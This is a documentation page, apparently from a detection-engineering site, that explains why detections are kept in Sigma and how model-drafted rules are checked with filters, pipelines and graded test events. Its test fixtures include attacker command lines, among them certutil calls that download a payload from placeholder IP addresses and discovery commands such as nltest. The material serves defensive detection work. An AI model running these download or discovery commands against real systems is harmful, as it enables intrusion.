---
icon: why
title: Why Sigma
description: Sigma keeps a detection readable as pipelines, filters and thresholds pile up, and that matters more when a model writes it.
---

Most detections start readable, then production adds index names, exclusions and a threshold to the same query string. After a few months nobody can tell which part is the detection, which is plumbing and which is an exclusion added during an incident. This page builds one detection in three steps with the real converted output at each, then shows what that means when a model writes the rules.

> [!TIP] Do this
> 1. Keep the rule, the site pipeline, the filters and the correlation in separate files.
> 2. Have models draft Sigma plus graded test events, never raw SIEM queries for detections you keep.
> 3. Gate every pull request with `sigma check` and a conversion through a pipeline that fails on unknown fields. [Testing in CI](/docs/ci) shows the workflow.

## One rule

The rule below matches seven Windows discovery tools by process path. The target pipelines map its field names to each SIEM's schema.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows,kusto@microsoft_xdr" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker in jsmith's session runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "An attacker in jsmith's session lists domain trusts with nltest", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"},
  {"_expect": false, "_note": "The user jsmith opens Notepad from the desktop", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\notepad.exe", "CommandLine": "notepad.exe"}
]
```

Every target is still easy to read. The Splunk query is one `IN` list of 128 characters, ES|QL spells out seven `ends_with` calls, and Defender's KQL names its table. `Image` becomes `process.executable` in Elastic and `FolderPath` in Defender, and those names belong to the pipeline, so they never appear in the rule.

## Exclusions

IT admins run `ipconfig` from their privileged access workstations, and an inventory agent runs `systeminfo` on every host each night. In a SIEM those exclusions become `NOT` clauses in the middle of the search. Sigma keeps them in a separate [filter](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-filters-specification.md) file that names the rules it applies to.

Before reading on, try to find the problem with this filter. The last test event is the same `nltest` an attacker ran, but from a stolen admin account on an ordinary workstation.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "Image": "C:\\Windows\\System32\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\SYSTEM", "ParentImage": "C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe", "Image": "C:\\Windows\\System32\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
```
```yaml filter focus="8-11"
title: Admins and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```

The filter trusts any `adm-` account wherever it runs, so the stolen account disappears. Pair the account with something the attacker does not control. Here admins only use their privileged access workstations, so the exclusion requires both the account and a `PAW-` host.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows" focus="9-18"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
```
```json events
[
  {"_expect": true, "_note": "An attacker on workstation WS-114 runs whoami /all from cmd", "Computer": "WS-114.corp.example", "User": "CONTOSO\\jsmith", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": false, "_note": "An admin checks network settings from their privileged access workstation", "Computer": "PAW-02.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "Image": "C:\\Windows\\System32\\ipconfig.exe", "CommandLine": "ipconfig /all"},
  {"_expect": false, "_note": "The inventory agent runs systeminfo as SYSTEM to collect hardware details", "Computer": "WS-201.corp.example", "User": "NT AUTHORITY\\SYSTEM", "ParentImage": "C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe", "Image": "C:\\Windows\\System32\\systeminfo.exe", "CommandLine": "systeminfo /fo csv"},
  {"_expect": true, "_note": "An attacker uses the stolen adm-lee account on a workstation to list trusts", "Computer": "WS-114.corp.example", "User": "CONTOSO\\adm-lee", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "Image": "C:\\Windows\\System32\\nltest.exe", "CommandLine": "nltest /domain_trusts"}
]
```
```yaml filter focus="8-10"
title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```
```yaml pipeline target="splunk" focus="6-8"
name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
```

The Splunk tab now carries the index and sourcetype from a site pipeline. The index, the detection, the admin exclusion and the inventory exclusion sit in one line of 333 characters, and nothing in it says which part is which. In Sigma they are three files, each with a title, an owner and its own history.

> [!FIELD] Splunk Threat Research Team, 2021
> Splunk's own detections separate exclusions the same way. The [whoami discovery detection](https://github.com/splunk/security_content/blob/develop/detections/endpoint/system_user_discovery_with_whoami.yml) in ESCU ends with a `system_user_discovery_with_whoami_filter` macro, a placeholder where each customer adds exclusions without editing the detection. Sigma filters apply the same idea across every rule and every backend.

The Defender tab is gone because the `microsoft_xdr` pipeline rejects a filter on `Computer`: its field list for `DeviceProcessEvents` has no entry for that name. [Advanced hunting](/docs/defender#two-processes-per-row) covers what the pipeline accepts.

## A threshold

Four different discovery commands from one user on one host within ten minutes is worth an alert. A [correlation rule](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md) refers to the base rule by name.

```sigma live targets="splunk@splunk_windows,esql@ecs_windows" focus="22-33"
title: Windows discovery command
id: 327cbf9e-089c-4431-b515-671da6b748db
name: windows_discovery_command
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\whoami.exe'
      - '\nltest.exe'
      - '\systeminfo.exe'
      - '\ipconfig.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\quser.exe'
  condition: selection
level: informational
---
title: Discovery burst on one host
correlation:
  type: value_count
  rules:
    - windows_discovery_command
  group-by:
    - Computer
    - User
  timespan: 10m
  condition:
    field: Image
    gte: 4
level: high
```
```yaml filter
title: Admins on their workstations and the inventory agent
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 327cbf9e-089c-4431-b515-671da6b748db # Windows discovery command
  selection_admins:
    User|startswith: 'CONTOSO\adm-'
    Computer|startswith: 'PAW-'
  selection_inventory:
    ParentImage: 'C:\Program Files\Contoso\Inventory\inventory-agent.exe'
  condition: not 1 of selection_*
```
```yaml pipeline target="splunk"
name: Contoso Splunk indexes
priority: 100
transformations:
  - id: sysmon_index
    type: add_condition
    conditions:
      index: sysmon
      sourcetype: 'XmlWinEventLog:Microsoft-Windows-Sysmon/Operational'
```

Splunk adds `bin`, `stats dc(Image)` and a final `search value_count >= 4`. ES|QL adds `date_trunc` buckets and `count_distinct`. The threshold sits on the last line and the exclusions are still in the middle of the first. This block has no test events because the evaluator does not count across events; [Password spraying](/docs/deeper/spraying) has an explorer for correlation windows.

## What grew

Character counts of the real converted queries. The Splunk column includes the site's index pipeline at every step, so its first row is longer than 128.

| Step | Sigma | Splunk | ES&#124;QL |
| --- | --- | --- | --- |
| One rule | 19 lines, 1 file | 210 characters | 385 characters |
| Exclusions | + 13 lines, 1 new file | 333 characters | 580 characters |
| A threshold | + 13 lines, 1 new file | 438 characters | 765 characters |

765 characters is still a short query. The problem is that it mixes one author's intent with three other people's decisions, and none of them is labelled.

| Task | Sigma | Native query |
| --- | --- | --- |
| Review an exclusion | A two-line diff in a titled filter file | A changed character range in a long string |
| Ownership | Engineers own rules, the platform team owns pipelines, the SOC owns filters | Everyone edits the same line |
| Add a new agent exclusion | One line in one filter that names every rule | Find and edit every search that mentions it |
| Move SIEMs | Change the pipeline once | Rewrite every detection |

Keep the generated queries in the repository too, regenerated by CI, so reviewers see the intent and the exact query in one pull request.

## When a model writes it

A model writes SPL or KQL in seconds, and Microsoft and Splunk ship assistants that do it from plain English. Microsoft's own documentation asks you to [review the generated query](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant) before acting on it. The short Sigma rule above is what a person can still review once pipelines, filters and correlations are applied.

Models also mix schemas. The draft below reads well, has ATT&CK tags and a sensible level, and uses a field name that exists nowhere.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="14-17"
title: Certutil downloads a file
id: 5c2d7a10-4b8e-4f3a-9d61-0e7b2c9a4f18
status: experimental
description: Detects certutil.exe fetching a file from a URL with the URL cache switch.
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
falsepositives:
  - Administrative scripts that fetch files with certutil
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

The Defender XDR conversion fails, because the `microsoft_xdr` pipeline checks every field against `DeviceProcessEvents` and lists the names it accepts. Splunk and ES|QL convert without complaint, and that query would run on schedule and never return a result. Neither download matches.

Before reading on, try to fix the rule in the editor. The Sigma name for the command line of a new process is short, and the test events already use it.

## Catching it before deployment

The fix is `CommandLine`, the [taxonomy](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md) name for process creation.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="14-17"
title: Certutil downloads a file
id: 5c2d7a10-4b8e-4f3a-9d61-0e7b2c9a4f18
status: experimental
description: Detects certutil.exe fetching a file from a URL with the URL cache switch.
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
falsepositives:
  - Administrative scripts that fetch files with certutil
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

The strict pipeline only catches names that exist nowhere. A model that has seen a lot of Defender KQL may write `ProcessCommandLine`, a real column, and the pipeline accepts it. This output comes from `sigma convert -t kusto -p microsoft_xdr` with pySigma-backend-kusto 1.0.1, the version this site uses.

```kusto [converted with sigma-cli]
DeviceProcessEvents
| where FolderPath endswith "\\certutil.exe" and (ProcessCommandLine contains "urlcache" and ProcessCommandLine contains "http")
```

The same rule converts for Splunk to a search on a field Sysmon data does not have. Only the test events, written in the Sigma schema, fail on every target. A pipeline that [fails on unmapped fields](/docs/pipelines) guards one SIEM, and graded events guard the rule's meaning everywhere. `sigma check` adds a third gate: its [ATT&CK tag validator](https://github.com/SigmaHQ/pySigma/blob/main/sigma/validators/core/tags.py) reports an invented tag such as `attack.t1218.099`.

> [!WARNING] A clean conversion is not a working rule
> Most backends turn any field name into a query. A hallucinated field produces a valid search that returns nothing, so treat "it converted" as a syntax check only.

## Grounding the model

Sigma is small, regular and public, and the [SigmaHQ repository](https://github.com/SigmaHQ/sigma) holds more than 3,000 rules to one set of conventions, many with [regression test data](https://github.com/SigmaHQ/sigma/tree/master/regression_data). Retrieval works well: show the model the closest existing rules and ask for a new one in the same style, as AttackIQ's experimental [SigmAIQ](https://github.com/AttackIQ/SigmAIQ/blob/master/sigmaiq/llm/README.md) does.

Research keeps choosing Sigma as the output. [LLMCloudHunter](https://arxiv.org/abs/2407.05194) reports that 99.18% of its GPT-4o rule candidates converted to Splunk queries. [SIGMERGE](https://www.usenix.org/conference/usenixsecurity26/presentation/cai) and MITRE CTID's [SigmaGen](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf) start from the finding that general models get rule syntax and ATT&CK mappings wrong, and ground them with known good rules.

> [!FIELD] Microsoft, 2026
> Microsoft's [CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/) asks agents to read a threat report, explore telemetry and produce Sigma rules and KQL, scored against emulated attacks. Removing the CTI-specific tools made every model worse. The tools that ground the model in real schemas and data carry much of the result.

A model translating SPL to KQL gives a different answer on a different day. A pySigma backend gives the same query for the same rule, pipeline and version, so you test it once. The metadata also survives conversion: a triage agent reading `logsource`, `tags`, `level` and `falsepositives` asks better questions than one reading a bare query.

## Where native queries win

Interactive hunting is the clearest case. A question asked at 2 a.m. needs a query to run once and throw away, so let the assistant write it natively and keep Sigma for the detections you keep.

Sigma also has no joins across tables, no lookups against asset or identity data, and no baselines. Those detections belong in the native language, in version control with test data. Backends have bugs, as [Community rules](/docs/packs#community-platforms) shows, and pipelines are code that needs tests. A team on one SIEM that plans to stay gains less from portability. The costs still fall on a few pipelines tested once, while readability pays off on every rule.

## A workflow that holds up

<Steps>

### Draft in Sigma

Give the model the threat report, the closest SigmaHQ rules and your log source's field list. Ask for a rule with tags, `falsepositives` and `level`, plus events graded with `_expect`.

### Validate and convert

Run `sigma check`, then convert with a pipeline that fails on unknown fields.

### Test against events

Run the rule against its own events and a sample of real data. A rule that matches its events but nothing in production has a field your data does not carry.

### Review the rule

Review the Sigma diff in a pull request. The converted query is a build artefact to read when something looks wrong.

</Steps>

## References

- [Sigma specification](https://github.com/SigmaHQ/sigma-specification)
- [Sigma filters specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-filters-specification.md)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [Sigma taxonomy appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md)
- [pySigma](https://github.com/SigmaHQ/pySigma)
- [pySigma ATT&CK tag validator](https://github.com/SigmaHQ/pySigma/blob/main/sigma/validators/core/tags.py)
- [pySigma Kusto backend field validation](https://github.com/AttackIQ/pySigma-backend-kusto/blob/main/sigma/pipelines/kusto_common/errors.py)
- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [SigmaHQ regression test data](https://github.com/SigmaHQ/sigma/tree/master/regression_data)
- [Splunk ESCU: System User Discovery With Whoami](https://github.com/splunk/security_content/blob/develop/detections/endpoint/system_user_discovery_with_whoami.yml)
- [AttackIQ SigmAIQ LLM tools](https://github.com/AttackIQ/SigmAIQ/blob/master/sigmaiq/llm/README.md)
- [Microsoft: Security Copilot query assistant in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant)
- [Splunk: Use Splunk AI Assistant for SPL](https://help.splunk.com/en/splunk-enterprise/search/splunk-ai-assistant/1.5.0/use-splunk-ai-assistant-for-spl/use-splunk-ai-assistant-for-spl)
- [LLMCloudHunter (arXiv 2407.05194)](https://arxiv.org/abs/2407.05194)
- [Cai et al., From Texts to Rules (USENIX Security 2026)](https://www.usenix.org/conference/usenixsecurity26/presentation/cai)
- [MITRE CTID: SigmaGen (APAC workshop, 2025)](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf)
- [Microsoft: CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/)
- [CTI-REALM paper (arXiv 2603.13517)](https://arxiv.org/abs/2603.13517)
